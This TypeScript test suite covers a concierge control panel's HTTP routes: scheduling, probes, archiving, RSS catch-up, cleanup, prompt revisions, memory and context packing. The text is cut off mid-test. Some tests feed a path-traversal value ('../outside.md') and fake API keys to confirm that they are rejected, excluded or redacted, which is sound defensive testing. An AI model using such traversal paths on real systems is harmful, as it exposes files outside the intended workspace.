/**
 * Automation, probe state machine, failure backfill, multi-workspace archiving, and `task_replies` contracts:
 * verifies `dailyAt` schedules actually fire, `judgeProbes` enforces cooldown and independent-probe firing,
 * `backfillFailures` reports failed domain tickets, multi-workspace archive keeps sibling epochs aligned,
 * and `task_replies` filters legacy epochs and sub-second timestamps accurately.
 */
import { describe, expect, it } from 'vitest'
import { EventEmitter } from 'node:events'
import { appendFileSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { pathToFileURL } from 'node:url'
import { Context } from '@deepseek-ai/cordis'
import { apply as applyPanel, applyAssistantStreamFrame, nativeOpenSpec, parseDailyAt, reverseApplyUnifiedHunks, scheduleNextAt, windowsExplorerTarget } from '../src/concierge-panel.ts'
import { ConciergeMemory } from '../src/concierge-memory.ts'
import { compressOutline, estimateTokens, listContextFiles, packWorkspace, readContextAttachments, scrubSecrets } from '../src/concierge-context.ts'
import { repliesOf } from '../src/concierge-lines.ts'
import { Prompts } from '../src/app/prompts.ts'
import { Store } from '../src/app/store.ts'
import { judgeProbes, runProbe, type Probe, type ProbeResult } from '../src/concierge-probe.ts'
// Pre-load assessment before concierge -> tool -> resources -> dsh -> assessment to avoid the pre-existing tool/assessment cycle.
import '../src/app/assessment.ts'
import { conciergeTools } from '../src/concierge.ts'

describe('dailyAt scheduling', () => {
  it('becomes due when the scheduled minute arrives after creation and advances to tomorrow once fired', () => {
    const created = new Date(2026, 10, 22, 7, 29, 0).getTime()
    const dueNow = new Date(2026, 10, 22, 7, 30, 5).getTime()
    const nextBeforeFire = scheduleNextAt({ dailyAt: '07:30', createdAt: new Date(created).toISOString() }, dueNow)
    expect(nextBeforeFire).toBeLessThanOrEqual(dueNow)

    const nextAfterFire = scheduleNextAt({ dailyAt: '07:30', lastAt: new Date(dueNow).toISOString() }, dueNow + 1000)
    expect(nextAfterFire).toBeGreaterThan(dueNow)
    expect(new Date(nextAfterFire).getDate()).toBe(23)
  })

  it('validates HH:MM bounds strictly', () => {
    expect(parseDailyAt('07:30')).toEqual({ hour: 7, minute: 30 })
    expect(parseDailyAt('23:59')).toEqual({ hour: 23, minute: 59 })
    expect(parseDailyAt('24:00')).toBeUndefined()
    expect(parseDailyAt('12:60')).toBeUndefined()
  })
})

describe('probe state machine and TCP safety', () => {
  const probes: Probe[] = [
    { id: 'a', type: 'http', url: 'http://127.0.0.1:1/' },
    { id: 'b', type: 'http', url: 'http://127.0.0.1:2/' },
  ]
  const res = (id: string, ok: boolean): ProbeResult => ({ id, ok, ms: 5, detail: ok ? 'ok' : 'down' })

  it('enforces cooldownSeconds on flapping probes without disabling fuse/quota on NaN guards', () => {
    const t0 = Date.UTC(2026, 5, 1, 10, 0, 0)
    const fired = judgeProbes({ probes: [probes[0]!], results: [res('a', false)], state: { consecutive: {}, open: {} },
      guards: { cooldownSeconds: 600, fuseAfter: Number.NaN, dailyQuota: Number.NaN }, now: t0 })
    expect(fired.status).toBe('fired')

    // Recovers at t0 + 60s.
    const rec = judgeProbes({ probes: [probes[0]!], results: [res('a', true)], state: fired.state,
      guards: { cooldownSeconds: 600 }, now: t0 + 60_000 })
    expect(rec.recovered).toHaveLength(1)

    // Fails again at t0 + 120s (still within 600s cooldown): must NOT fire a new ticket.
    const suppressed = judgeProbes({ probes: [probes[0]!], results: [res('a', false)], state: rec.state,
      guards: { cooldownSeconds: 600 }, now: t0 + 120_000 })
    expect(suppressed.status).toBe('waiting')
    expect(suppressed.fresh).toEqual([])

    // Fails again after cooldown expires: fires.
    const refired = judgeProbes({ probes: [probes[0]!], results: [res('a', false)], state: rec.state,
      guards: { cooldownSeconds: 600 }, now: t0 + 601_000 })
    expect(refired.status).toBe('fired')
  })

  it('does not let one fused probe suppress a newly failing sibling probe, and emits partial recovery threads', () => {
    const t0 = Date.UTC(2026, 5, 1, 10, 0, 0)
    const state = {
      consecutive: { a: 5, b: 0 },
      open: { a: new Date(t0 - 300_000).toISOString() },
      openThread: 'probe-aaa',
      openThreads: { a: 'probe-aaa' },
    }
    // Probe A is already fused (consecutive becomes 6 >= fuseAfter 3), Probe B fails for the first time.
    const verdict = judgeProbes({ probes, results: [res('a', false), res('b', false)], state, guards: { fuseAfter: 3 }, now: t0 })
    expect(verdict.status).toBe('fired')
    expect(verdict.fresh.map(r => r.id)).toEqual(['b'])

    // Now Probe A recovers while Probe B stays down: Probe A's thread still gets a recovery receipt.
    const withBThread = { ...verdict.state, openThreads: { ...verdict.state.openThreads, b: 'probe-bbb' } }
    const partial = judgeProbes({ probes, results: [res('a', true), res('b', false)], state: withBThread, guards: { fuseAfter: 3 }, now: t0 + 60_000 })
    expect(partial.recoveredThreads).toEqual([{ thread: 'probe-aaa', probes: [res('a', true)] }])
  })

  it('returns ok=false instead of throwing on invalid TCP port', async () => {
    const bad = await runProbe({ id: 'bad-port', type: 'tcp', host: '127.0.0.1', port: 99999 })
    expect(bad.ok).toBe(false)
    expect(bad.detail).toContain('非法')
  })
})

describe('concierge panel backfillFailures and multi-workspace archive sync', () => {
  it('backfills failed domain tickets and syncs sibling workspace epochs on archive', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'dsh-concierge-auto-'))
    const dropDir = join(dir, 'drop')
    const routes = new Map<string, (req: unknown, res: unknown) => void | Promise<void>>()
    let currentEpoch = 1
    const tickets = [{
      id: 't-fail',
      title: 'Broken prepare',
      createdAt: '2026-01-01T00:00:00.000Z',
      updatedAt: '2026-01-01T00:01:00.000Z',
      channels: [{ source: 'chat', thread: 'chat:ch-a:panel-1', address: { conversation: 'ch-a', thread: 'panel-1' } }],
      assignments: [{ id: 'a1', state: 'ended', createdAt: '2026-01-01T00:00:00.000Z',
        report: { state: 'failed', summary: 'prepare exited 2', at: '2026-01-01T00:01:00.000Z' } }],
      inputs: [], undelivered: [],
      origin: { triggerId: 'tr-1', triggerIds: ['tr-1'] },
    }]
    const ctx = new Context()
    ctx.reflect.provide('webServer', {
      port: 3082,
      register: ({ path, handler }: { path: string; handler: (req: unknown, res: unknown) => void | Promise<void> }) => {
        routes.set(path, handler)
        return () => { routes.delete(path) }
      },
    })
    let pausedState = false
    let ticketListCalls = 0
    const byThreadCalls: string[] = []
    ctx.reflect.provide('orchestrator', {
      machine: { stateDir: dir },
      health: { runtime: { state: 'ready', detail: 'OK' }, chat: { state: 'ready', detail: 'Connected' } },
      load: { running: 1, queued: 2 },
      store: {
        tickets: { list: () => { ticketListCalls++; return tickets } },
        decisions: { byThread: (key: string) => { byThreadCalls.push(key); return [] } },
        settings: () => ({ paused: pausedState, executor: { maxWorkers: 4, prepare: '' } }),
      },
      settings: {
        pause: async (paused: boolean) => { pausedState = paused; return { paused } },
      },
      get epoch() { return currentEpoch },
      inFlight: () => [],
      rotateGeneration: async () => {
        currentEpoch += 1
        return { previousMasterId: 'm-1', masterId: `m-e${currentEpoch}`, epoch: currentEpoch }
      },
    })
    applyPanel(ctx, { dropDir, conversation: 'ch-a', sender: 'finch' })
    const call = async (path: string, method = 'GET', body?: unknown) => {
      const req = Object.assign(new EventEmitter(), {
        method, url: path,
        headers: { host: '127.0.0.1:3082', 'x-concierge-request': '1', 'content-type': 'application/json' },
      })
      let status = 200
      let out = ''
      const res = { writeHead: (code: number) => { status = code }, end: (chunk = '') => { out += chunk } }
      const routePath = path.split('?')[0]!
      const done = Promise.resolve(routes.get(routePath)!(req, res))
      if (method === 'POST') {
        if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
        req.emit('end')
      }
      await done
      return { status, body: out ? JSON.parse(out) as Record<string, unknown> : undefined }
    }
    try {
      // Save two workspaces and trigger /concierge/state so backfillFailures runs.
      await call('/concierge/store', 'POST', {
        workspaces: [{ id: 'ws-a', name: 'A', dir: join(dir, 'a') }, { id: 'ws-b', name: 'B', dir: join(dir, 'b') }],
        channels: [
          { id: 'ch-a', workspaceId: 'ws-a', kind: 'group', name: '组A', roleIds: ['dev'] },
          { id: 'ch-b', workspaceId: 'ws-b', kind: 'group', name: '组B', roleIds: ['dev'] },
        ],
      })
      await call('/concierge/state', 'GET')
      const outboxLines = readFileSync(join(dropDir, 'outbox.jsonl'), 'utf8').trim().split('\n').map(l => JSON.parse(l) as Record<string, unknown>)
      expect(outboxLines.some(line => line.id === 'failed-t-fail' && String(line.text).includes('prepare exited 2'))).toBe(true)

      // Archiving ws-a advances ws-b to epoch 2 as well so global runtime.epoch replies never vanish in ws-b.
      const arch = await call('/concierge/archive', 'POST', { workspaceId: 'ws-a', carryOverSummary: '' })
      expect(arch.status).toBe(200)
      const persisted = JSON.parse(readFileSync(join(dir, 'concierge-store.json'), 'utf8')) as { workspaces: { id: string; currentEpoch: number }[] }
      expect(persisted.workspaces.find(w => w.id === 'ws-a')?.currentEpoch).toBe(2)
      expect(persisted.workspaces.find(w => w.id === 'ws-b')?.currentEpoch).toBe(2)

      // /concierge/state revision must stay stable on unchanged repeat fetches, unaffected by ?epoch=1 reads, and bump on /concierge/store.
      const s1 = await call('/concierge/state', 'GET')
      expect(s1.status).toBe(200)
      const rev1 = s1.body!.rev as number
      expect(typeof rev1).toBe('number')
      const s2 = await call(`/concierge/state?rev=${rev1}`, 'GET')
      expect(s2.status).toBe(204)

      const past = await call('/concierge/state?epoch=1', 'GET')
      expect(past.status).toBe(200)
      const s3 = await call(`/concierge/state?rev=${rev1}`, 'GET')
      expect(s3.status).toBe(204)

      await call('/concierge/store', 'POST', {
        workspaces: [{ id: 'ws-a', name: 'A-renamed', dir: join(dir, 'a') }, { id: 'ws-b', name: 'B', dir: join(dir, 'b') }],
      })
      const s4 = await call(`/concierge/state?rev=${rev1}`, 'GET')
      expect(s4.status).toBe(200)
      expect(s4.body!.rev).toBeGreaterThan(rev1)

      // /concierge/messages paginates both replies (before) and sent (beforeSent).
      appendFileSync(join(dropDir, 'inbox.jsonl'), [
        JSON.stringify({ id: 'm1', conversation: 'ch-a', thread: 't1', sender: 'finch', text: 'msg 1', at: '2026-01-01T00:00:01Z', epoch: 2 }),
        JSON.stringify({ id: 'm2', conversation: 'ch-a', thread: 't2', sender: 'finch', text: 'msg 2', at: '2026-01-01T00:00:02Z', epoch: 2 }),
        JSON.stringify({ id: 'm3', conversation: 'ch-a', thread: 't3', sender: 'finch', text: 'msg 3', at: '2026-01-01T00:00:03Z', epoch: 2 }),
      ].join('\n') + '\n')
      appendFileSync(join(dropDir, 'outbox.jsonl'), [
        JSON.stringify({ id: 'r1', conversation: 'ch-a', thread: 't1', kind: 'reply', ticket: null, text: 'rep 1', at: '2026-01-01T00:00:01Z', epoch: 2 }),
        JSON.stringify({ id: 'r2', conversation: 'ch-a', thread: 't2', kind: 'reply', ticket: null, text: 'rep 2', at: '2026-01-01T00:00:02Z', epoch: 2 }),
        JSON.stringify({ id: 'r3', conversation: 'ch-a', thread: 't3', kind: 'reply', ticket: null, text: 'rep 3', at: '2026-01-01T00:00:03Z', epoch: 2 }),
      ].join('\n') + '\n')
      const page = await call('/concierge/messages?before=r3&beforeSent=m3&limit=1', 'GET')
      expect(page.status).toBe(200)
      expect((page.body!.replies as { id: string }[]).map(x => x.id)).toEqual(['r2'])
      expect(page.body!.hasMore).toBe(true)
      expect((page.body!.sent as { id: string }[]).map(x => x.id)).toEqual(['m2'])
      expect(page.body!.hasMoreSent).toBe(true)

      // /concierge/system aggregates health, executor load, pause state, and counts; /concierge/executor/pause toggles pause.
      const sysBefore = await call('/concierge/system', 'GET')
      expect(sysBefore.status).toBe(200)
      expect(sysBefore.body!.epoch).toBe(2)
      expect(sysBefore.body!.executor).toMatchObject({ paused: false, running: 1, queued: 2, maxWorkers: 4, prepareEnabled: false })
      expect((sysBefore.body!.health as Record<string, { state: string }>).runtime?.state).toBe('ready')

      const pausedRes = await call('/concierge/executor/pause', 'POST', { paused: true })
      expect(pausedRes.status).toBe(200)
      expect(pausedRes.body).toEqual({ ok: true, paused: true })
      const sysAfter = await call('/concierge/system', 'GET')
      expect(sysAfter.body!.executor).toMatchObject({ paused: true })

      // RSS catch-up after downtime: only a truly fresh latest issue auto-dispatches; older missed issues go to
      // `pendingHistory` so the human explicitly decides whether to run or dismiss them (never auto-flooding).
      const todayIso = new Date().toISOString().slice(0, 10)
      const rssXml = `<?xml version="1.0" encoding="UTF-8"?><rss><channel>
        <item><title>${todayIso}</title><link>https://example.test/issue-05</link><content:encoded><![CDATA[<p>Latest news <a href="https://example.test/n5">link</a> #1</p>]]></content:encoded></item>
        <item><title>2026-01-04</title><link>https://example.test/issue-04</link><content:encoded><![CDATA[<p>Old news 4 <a href="https://example.test/n4">link</a> #1</p>]]></content:encoded></item>
        <item><title>2026-01-03</title><link>https://example.test/issue-03</link><content:encoded><![CDATA[<p>Old news 3 <a href="https://example.test/n3">link</a> #1</p>]]></content:encoded></item>
      </channel></rss>`
      const origFetch = globalThis.fetch
      globalThis.fetch = (async (url: unknown) => {
        if (String(url) === 'https://example.test/rss.xml') return new Response(rssXml, { status: 200 })
        return origFetch(url as Parameters<typeof origFetch>[0])
      }) as typeof fetch
      try {
        writeFileSync(join(dir, 'concierge-feeds.json'), JSON.stringify({
          feeds: [{
            id: 'fd-catchup', kind: 'rss', name: '早报', url: 'https://example.test/rss.xml',
            channelId: 'ch-a', enabled: true, everySeconds: 1800,
            seen: ['https://example.test/issue-01'], seenLinks: [],
          }],
        }))
        const beforeInbox = readFileSync(join(dropDir, 'inbox.jsonl'), 'utf8').trim().split('\n').length
        const polled = await call('/concierge/feed', 'POST', { action: 'poll' })
        expect(polled.status).toBe(200)
        for (let i = 0; i < 40; i++) {
          const cur = JSON.parse(readFileSync(join(dir, 'concierge-feeds.json'), 'utf8')) as { feeds: { status?: string; note?: string; seen?: string[] }[] }
          if (cur.feeds[0]?.status === 'fired') break
          await new Promise(r => setTimeout(r, 25))
        }
        const afterInbox = readFileSync(join(dropDir, 'inbox.jsonl'), 'utf8').trim().split('\n')
        const added = afterInbox.slice(beforeInbox).map(l => JSON.parse(l) as { display?: string })
        expect(added.length).toBe(1)
        expect(added[0]?.display).toContain(todayIso)
        const savedFeed = (JSON.parse(readFileSync(join(dir, 'concierge-feeds.json'), 'utf8')) as { feeds: { note?: string; seen?: string[] }[] }).feeds[0]!
        expect(savedFeed.note).toContain('2 期历史旧刊待你确认')
        expect(savedFeed.seen).toContain('https://example.test/issue-03')

        // Pending historical items are exposed for human choice: running one dispatches it, dismissing removes the other.
        const histRes = await call('/concierge/history-pending', 'GET')
        expect(histRes.status).toBe(200)
        const histItems = histRes.body!.items as { id: string; date?: string }[]
        expect(histItems.length).toBe(2)

        const runOne = await call('/concierge/history-pending', 'POST', { action: 'run', id: histItems[0]!.id })
        expect(runOne.status).toBe(200)
        expect(runOne.body).toMatchObject({ ok: true, dispatched: 1, remaining: 1 })
        const afterManual = readFileSync(join(dropDir, 'inbox.jsonl'), 'utf8').trim().split('\n')
        expect(afterManual.length).toBe(afterInbox.length + 1)

        const dismissOne = await call('/concierge/history-pending', 'POST', { action: 'dismiss', id: histItems[1]!.id })
        expect(dismissOne.status).toBe(200)
        expect(dismissOne.body).toMatchObject({ ok: true, remaining: 0 })

        // /concierge/cleanup inspects and safely removes ended work dirs & verify cache without touching active ticket dirs.
        const workRoot = join(dir, 'work')
        const endedWork = join(workRoot, 'ended-old-ticket')
        mkdirSync(endedWork, { recursive: true })
        writeFileSync(join(endedWork, 'note.txt'), 'old')
        const verifyDir = join(dir, 'concierge-verify')
        mkdirSync(verifyDir, { recursive: true })
        // Active ticket cache (t-fail is not ended) must be preserved; ended/orphaned cache is cleaned.
        writeFileSync(join(verifyDir, 't-fail.json'), '{"ok":false}')
        writeFileSync(join(verifyDir, 'ended-old.json'), '{"ok":true}')

        const clScan = await call('/concierge/cleanup', 'GET')
        expect(clScan.status).toBe(200)
        expect(clScan.body).toMatchObject({ workDirs: 1, verifyFiles: 1 })
        const clRun = await call('/concierge/cleanup', 'POST', { scope: 'all' })
        expect(clRun.status).toBe(200)
        expect(clRun.body).toMatchObject({ ok: true, removedWorkDirs: 1, removedVerify: 1 })
        const clAfter = await call('/concierge/cleanup', 'GET')
        expect(clAfter.body).toMatchObject({ workDirs: 0, verifyFiles: 0 })

        // /concierge/studio/* creates, reads, lists, edits docs/PPT decks inside workspace and rejects path traversal.
        const createdDeck = await call('/concierge/studio/file', 'POST', {
          action: 'create', workspaceId: 'ws-a', path: 'q4-review', kind: 'deck',
        })
        expect(createdDeck.status).toBe(200)
        expect(createdDeck.body).toMatchObject({ ok: true, path: 'q4-review.deck.md', kind: 'deck' })

        // Conditional ?mtime= polling returns 204 when unchanged and 200 after a save.
        const mtime1 = createdDeck.body!.mtimeMs as number
        const unchanged = await call(`/concierge/studio/file?workspaceId=ws-a&path=q4-review.deck.md&mtime=${mtime1}`, 'GET')
        expect(unchanged.status).toBe(204)
        await new Promise(r => setTimeout(r, 15))
        const savedDeck = await call('/concierge/studio/file', 'POST', {
          action: 'save', workspaceId: 'ws-a', path: 'q4-review.deck.md', content: '# Updated Deck\n\n---\n\n## Slide 2\n',
        })
        expect(savedDeck.status).toBe(200)
        const updatedFetch = await call(`/concierge/studio/file?workspaceId=ws-a&path=q4-review.deck.md&mtime=${mtime1}`, 'GET')
        expect(updatedFetch.status).toBe(200)
        expect(updatedFetch.body!.content).toContain('# Updated Deck')

        // Repeat /concierge/state calls share one store.tickets.list() scan and do not repeat N+1 byThread queries on old orphans.
        appendFileSync(join(dropDir, 'inbox.jsonl'),
          JSON.stringify({ id: 'old-orphan-1', conversation: 'ch-a', thread: 'th-old-orphan', from: 'finch', text: 'stale msg', at: '2025-01-01T00:00:00Z', epoch: 2 }) + '\n')
        byThreadCalls.length = 0
        ticketListCalls = 0
        await call('/concierge/state', 'GET')
        expect(ticketListCalls).toBe(1)
        const orphanHits1 = byThreadCalls.filter(k => k.endsWith('th-old-orphan')).length
        expect(orphanHits1).toBe(1)
        ticketListCalls = 0
        await call('/concierge/state', 'GET')
        expect(ticketListCalls).toBe(1)
        const orphanHits2 = byThreadCalls.filter(k => k.endsWith('th-old-orphan')).length
        expect(orphanHits2).toBe(1)

        const studioList = await call('/concierge/studio/files?workspaceId=ws-a', 'GET')
        expect(studioList.status).toBe(200)
        expect((studioList.body!.files as { rel: string }[]).some(f => f.rel === 'q4-review.deck.md')).toBe(true)

        const traversal = await call('/concierge/studio/file?workspaceId=ws-a&path=../outside.md', 'GET')
        expect(traversal.status).toBe(400)

        const askRes = await call('/concierge/studio/ask', 'POST', {
          workspaceId: 'ws-a', channelId: 'ch-a', path: 'q4-review.deck.md', kind: 'deck', instruction: '加一页预算对比',
        })
        expect(askRes.status).toBe(200)
        expect(askRes.body).toMatchObject({ ok: true, path: 'q4-review.deck.md' })

        // /concierge/memory reads and persists global intent & per-channel memory.md.
        const saveIntent = await call('/concierge/memory', 'POST', { action: 'save-intent', text: '保持最小改动' })
        expect(saveIntent.status).toBe(200)
        const saveCh = await call('/concierge/memory', 'POST', { action: 'save-channel', channelId: 'ch-a', text: '# 记忆\n- 完成 A' })
        expect(saveCh.status).toBe(200)
        const mem = await call('/concierge/memory', 'GET')
        expect(mem.status).toBe(200)
        expect(mem.body!.intent).toBe('保持最小改动')
        expect((mem.body!.channels as { channelId: string; text: string }[]).find(c => c.channelId === 'ch-a')?.text).toContain('完成 A')
        expect(Array.isArray(mem.body!.ledger)).toBe(true)
        const ledgerRes = await call('/concierge/ledger', 'GET')
        expect(ledgerRes.status).toBe(200)
        expect(Array.isArray(ledgerRes.body!.entries)).toBe(true)
        const clearCh = await call('/concierge/memory', 'POST', { action: 'clear-channel', channelId: 'ch-a' })
        expect(clearCh.status).toBe(200)
      } finally {
        globalThis.fetch = origFetch
      }
    } finally {
      await ctx.fiber.dispose()
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('task_replies generation and timestamp filtering', () => {
  it('hides legacy epoch-less gen-1 replies in gen 2 and compares timestamps numerically', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'dsh-concierge-replies-'))
    try {
      appendFileSync(join(dir, 'outbox.jsonl'), [
        JSON.stringify({ id: 'r1', conversation: 'ch-main', thread: 't1', kind: 'reply', ticket: null, text: 'old gen1', at: '2026-12-04T15:00:00.500Z' }),
        JSON.stringify({ id: 'r2', conversation: 'ch-main', thread: 't2', kind: 'reply', ticket: null, text: 'new gen2', at: '2026-12-04T15:00:00.500Z', epoch: 2 }),
      ].join('\n') + '\n')
      let epoch = 2
      const tools = conciergeTools(dir, 'finch', () => epoch)
      const readReplies = tools.find(t => t.name === 'task_replies')!
      const gen2 = await readReplies.execute({ conversation: 'ch-main', since: '2026-12-04T15:00:00Z', limit: 20 }, new AbortController().signal) as { replies: { text: string }[] }
      expect(gen2.replies.map(r => r.text)).toEqual(['new gen2'])

      epoch = 1
      const gen1 = await readReplies.execute({ conversation: 'ch-main', since: '2026-12-04T15:00:00Z', limit: 20 }, new AbortController().signal) as { replies: { text: string }[] }
      expect(gen1.replies.map(r => r.text)).toEqual(['old gen1'])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('incremental JSONL cache (repliesOf)', () => {
  it('handles cold read, cached hit, tail append, partial-line completion, and file truncation', () => {
    const dir = mkdtempSync(join(tmpdir(), 'dsh-concierge-cache-'))
    const file = join(dir, 'outbox.jsonl')
    try {
      const line1 = JSON.stringify({ id: 'r1', conversation: 'c1', thread: 't1', kind: 'reply', ticket: null, text: 'one', at: '2026-01-01T00:00:01Z' })
      const line2 = JSON.stringify({ id: 'r2', conversation: 'c1', thread: 't2', kind: 'reply', ticket: null, text: 'two', at: '2026-01-01T00:00:02Z' })
      const line3 = JSON.stringify({ id: 'r3', conversation: 'c1', thread: 't3', kind: 'reply', ticket: null, text: 'three', at: '2026-01-01T00:00:03Z' })
      writeFileSync(file, `${line1}\n`)
      expect(repliesOf(dir).map(r => r.id)).toEqual(['r1'])
      // Repeat read hits cache
      expect(repliesOf(dir).map(r => r.id)).toEqual(['r1'])
      // Append complete line (tail read)
      appendFileSync(file, `${line2}\n`)
      expect(repliesOf(dir).map(r => r.id)).toEqual(['r1', 'r2'])
      // Append partial line (cut in half), then complete it
      const half = Math.floor(line3.length / 2)
      appendFileSync(file, line3.slice(0, half))
      expect(repliesOf(dir).map(r => r.id)).toEqual(['r1', 'r2'])
      appendFileSync(file, `${line3.slice(half)}\n`)
      expect(repliesOf(dir).map(r => r.id)).toEqual(['r1', 'r2', 'r3'])
      // Truncate/replace file resets cache cleanly
      writeFileSync(file, `${line2}\n`)
      expect(repliesOf(dir).map(r => r.id)).toEqual(['r2'])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('/concierge/prompts system prompt editor API', () => {
  it('reads, saves, previews, detects conflicts, and restores defaults/revisions through Prompts', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'dsh-concierge-prompts-'))
    const dropDir = join(dir, 'chat')
    const store = new Store(join(dir, 'state.sqlite'))
    const prompts = new Prompts(store, () => 60_000, () => [], () => false)
    const routes = new Map<string, (req: unknown, res: unknown) => void | Promise<void>>()
    const ctx = new Context()
    const notified: string[] = []
    ctx.reflect.provide('webServer', {
      register: ({ path, handler }: { path: string; handler: (req: unknown, res: unknown) => void | Promise<void> }) => {
        routes.set(path, handler)
        return () => { routes.delete(path) }
      },
    })
    ctx.reflect.provide('orchestrator', {
      machine: { stateDir: dir, promptMaxChars: { get: () => 60_000 } },
      store,
      prompts,
      sessions: {
        notify: (name: string) => { notified.push(name) },
        delivery: async () => ({ delivered: true }),
        status: () => ({}),
      },
    })
    applyPanel(ctx, { dropDir, conversation: 'ch-a', sender: 'finch' })
    const call = async (path: string, method = 'GET', body?: unknown) => {
      const req = Object.assign(new EventEmitter(), {
        method, url: path,
        headers: { host: '127.0.0.1:3082', 'x-concierge-request': '1', 'content-type': 'application/json' },
      })
      let status = 200
      let out = ''
      const res = { writeHead: (code: number) => { status = code }, end: (chunk = '') => { out += chunk } }
      const routePath = path.split('?')[0]!
      const done = Promise.resolve(routes.get(routePath)!(req, res))
      if (method === 'POST') {
        if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
        req.emit('end')
      }
      await done
      return { status, body: out ? JSON.parse(out) as Record<string, unknown> : undefined }
    }
    try {
      const initial = await call('/concierge/prompts', 'GET')
      expect(initial.status).toBe(200)
      expect((initial.body!.current as { revision: number }).revision).toBe(0)
      expect((initial.body!.parts as { key: string }[]).some(p => p.key === 'runtime/shared')).toBe(true)

      const defaults = initial.body!.defaults as Record<string, unknown>
      const custom = {
        ...defaults,
        communication: '回复保持简洁中文，先说结论再列要点。',
        overrides: { 'runtime/shared': { text: 'Custom shared instruction for all agents.' } },
      }
      const prev = await call('/concierge/prompts', 'POST', { action: 'preview', config: custom })
      expect(prev.status).toBe(200)
      expect(String(prev.body!.orchestrator)).toContain('回复保持简洁中文')
      expect(String(prev.body!.worker)).toContain('Custom shared instruction for all agents.')

      const saved = await call('/concierge/prompts', 'POST', { action: 'save', config: custom, baseRevision: 0 })
      expect(saved.status).toBe(200)
      expect(saved.body!.revision).toBe(1)
      expect(notified).toContain('prompts')

      // Stale baseRevision must be rejected cleanly with HTTP 409 Conflict
      const conflict = await call('/concierge/prompts', 'POST', { action: 'save', config: custom, baseRevision: 0 })
      expect(conflict.status).toBe(409)
      expect(String(conflict.body!.error)).toContain('最新版本')

      // Restore defaults creates revision 2, then restore-revision brings rev 1 back as rev 3
      const reset = await call('/concierge/prompts', 'POST', { action: 'restore-defaults', baseRevision: 1 })
      expect(reset.status).toBe(200)
      expect(reset.body!.revision).toBe(2)

      const rollback = await call('/concierge/prompts', 'POST', { action: 'restore-revision', revision: 1, baseRevision: 2 })
      expect(rollback.status).toBe(200)
      expect(rollback.body!.revision).toBe(3)
      expect(prompts.current().config.communication).toBe('回复保持简洁中文，先说结论再列要点。')

      // /concierge/onboarding persists provider/API key to env file and masks secret on read.
      const origEnvFile = process.env.DSH_SUPERAGENT_ENV_FILE
      process.env.DSH_SUPERAGENT_ENV_FILE = join(dir, 'desktop.env')
      try {
        const obSave = await call('/concierge/onboarding', 'POST', {
          provider: 'deepseek', baseUrl: 'https://api.deepseek.com/v1', apiKey: 'sk-test-1234567890', model: 'deepseek-chat',
        })
        expect(obSave.status).toBe(200)
        expect(obSave.body!.configured).toBe(true)
        const obRead = await call('/concierge/onboarding', 'GET')
        expect(obRead.status).toBe(200)
        expect(obRead.body).toMatchObject({ configured: true, provider: 'deepseek', baseUrl: 'https://api.deepseek.com/v1', model: 'deepseek-chat' })
        expect(String(obRead.body!.apiKeyMasked)).toContain('••••')
        expect(String(obRead.body!.apiKeyMasked)).not.toContain('123456')
      } finally {
        if (origEnvFile === undefined) delete process.env.DSH_SUPERAGENT_ENV_FILE
        else process.env.DSH_SUPERAGENT_ENV_FILE = origEnvFile
      }

      // /concierge/memory-kb: add, FTS5 search, pin, supersede, recall
      const kbAdd = await call('/concierge/memory-kb', 'POST', {
        action: 'add', title: '工具链路径', category: 'preference', content: 'Rust 工具链和缓存统一放在 G 盘目录，不要占用 C 盘空间。',
        tags: ['rust', 'windows'], pinned: true,
      })
      expect(kbAdd.status).toBe(200)
      const kbId = (kbAdd.body!.entry as { id: string }).id
      const kbSearch = await call('/concierge/memory-kb?q=' + encodeURIComponent('工具链'), 'GET')
      expect(kbSearch.status).toBe(200)
      expect((kbSearch.body!.items as { id: string }[]).some(x => x.id === kbId)).toBe(true)
      const kbSup = await call('/concierge/memory-kb', 'POST', {
        action: 'supersede', id: kbId, content: 'Rust 与 Node 构建缓存全部放在 G:\\rust，C 盘仅留系统文件。',
      })
      expect(kbSup.status).toBe(200)
      const kbRecall = await call('/concierge/memory-kb', 'POST', { action: 'recall', query: 'Rust 放哪里' })
      expect(kbRecall.status).toBe(200)
      expect(String(kbRecall.body!.block)).toContain('G:\\rust')
      expect(String(kbRecall.body!.block)).not.toContain('不要占用 C 盘空间')

      // /concierge/context/{files,pack,budget}
      const wsDir = join(dir, 'sample-ws')
      mkdirSync(wsDir, { recursive: true })
      writeFileSync(join(wsDir, 'app.ts'), 'export function hello(name: string): string {\n  const key = "sk-1234567890abcdefghijklmnop"\n  return name + key\n}\n')
      writeFileSync(join(wsDir, '.env'), 'SECRET=should_never_be_exposed\n')
      await call('/concierge/store', 'POST', {
        workspaces: [{ id: 'ws-ctx', name: 'ctx', dir: wsDir }],
        channels: [{ id: 'ch-ctx', workspaceId: 'ws-ctx', kind: 'group', name: '全员群', roleIds: ['dev'] }],
        roles: [{ id: 'dev', name: '开发者', color: '#4e8cf5', prompt: '写代码' }],
      })
      const ctxFiles = await call('/concierge/context/files?workspaceId=ws-ctx', 'GET')
      expect(ctxFiles.status).toBe(200)
      const paths = (ctxFiles.body!.files as { rel: string }[]).map(f => f.rel)
      expect(paths).toContain('app.ts')
      expect(paths).not.toContain('.env')

      const ctxPack = await call('/concierge/context/pack', 'POST', { workspaceId: 'ws-ctx', mode: 'outline' })
      expect(ctxPack.status).toBe(200)
      expect(ctxPack.body!.filesIncluded).toBe(1)
      expect(Number(ctxPack.body!.redactedCount)).toBeGreaterThanOrEqual(1)
      expect(String(ctxPack.body!.text)).not.toContain('sk-1234567890abcdefghijklmnop')

      const ctxBudget = await call('/concierge/context/budget?workspaceId=ws-ctx&channelId=ch-ctx', 'GET')
      expect(ctxBudget.status).toBe(200)
      expect((ctxBudget.body!.memory as { total: number }).total).toBeGreaterThanOrEqual(1)

      // /concierge/prefs persists UI appearance across port rollovers
      const prefsSave = await call('/concierge/prefs', 'POST', { themePref: 'dark', fontSize: 15, sideW: 280 })
      expect(prefsSave.status).toBe(200)
      const prefsRead = await call('/concierge/prefs', 'GET')
